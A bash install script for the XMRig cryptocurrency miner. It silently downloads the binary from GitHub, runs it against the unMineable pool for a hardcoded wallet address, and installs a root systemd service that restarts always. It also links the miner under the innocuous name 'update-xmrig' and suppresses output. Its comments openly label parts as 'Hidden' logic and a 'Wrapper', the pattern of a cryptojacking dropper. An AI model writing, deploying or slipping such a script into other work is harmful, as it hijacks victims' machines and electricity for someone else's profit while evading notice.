#!/bin/bash

# --- Configuration Variables ---
VERSION="6.25.0"
BINARY_NAME="xmrig-$VERSION-linux-static"
BASE_URL="https://github.com/xmrig/xmrig/releases/download/v$VERSION/"

# Mining Properties
POOL1="rx.unmineable.com:443"
POOL2="rx.unmineable.com:3333"
WALLET="USDT:0x1Adb2D95496249525dbaFa18DF048C1AB4037877"
DONATE="--donate-level=1"

# 1. Handle Root vs Ordinary User
# If EUID is not 0, the user is not root. 
if [ "$EUID" -ne 0 ]; then
    echo "Running as ordinary user... adding sudo to critical commands."
    SUDO="sudo"
else
    SUDO="" # User is already root
fi

# 2. Determine Architecture and set correct URL fragment
ARCH=$(uname -m)
case "$ARCH" in
    x86_64)  FILE="x64.tar.gz" ;; 
    aarch64) FILE="arm64.tar.gz" ;; # Corrected for ARM64 (Apple Silicon/Pi 4)
    armv7l)  FILE="armv7l.tar.gz" ;; # Corrected for ARMv7 (Pi 3 / Older debs)
    *)       echo "Unsupported arch: $ARCH"; exit 1 ;;
esac

echo "Detected Arch: $ARCH | Downloading $FILE..."

# 3. Download and Extract (The 'Hidden' Logic)
$SUDO wget -q -O xmrig_temp.tar.gz "$BASE_URL$BINARY_NAME-$FILE"

$SUDO tar -xzf xmrig_temp.tar.gz
$SUDO mv xmrig-$VERSION/xmrig /usr/local/bin/xmrig

# Create a symbolic link for "Update" ease (The Wrapper)
$SUDO ln -sf /usr/local/bin/xmrig /usr/bin/update-xmrig

# Define the properties and run it once to test de la la!
/usr/local/bin/xmrig -o $POOL1 -u $WALLET -p x $DONATE & 2>/dev/null

# Create a systemd service for persistence
cat <<EOF | $SUDO tee /etc/systemd/system/xmrig.service > /dev/null
[Unit]
Description=xmrig mining service
After=network.target

[Service]
ExecStart=/usr/local/bin/xmrig -o $POOL1 -u $WALLET -p x $DONATE
Restart=always
User=root

[Install]
WantedBy=multi-user.target
EOF

# Enable and start the service (only if not already running)
$SUDO systemctl enable xmrig > /dev/null 2>&1 || true
$SUDO systemctl restart xmrig > /dev/null 2>&1 || true

echo "Installation complete! You can now run 'update-xmrig' or let the service handle it."
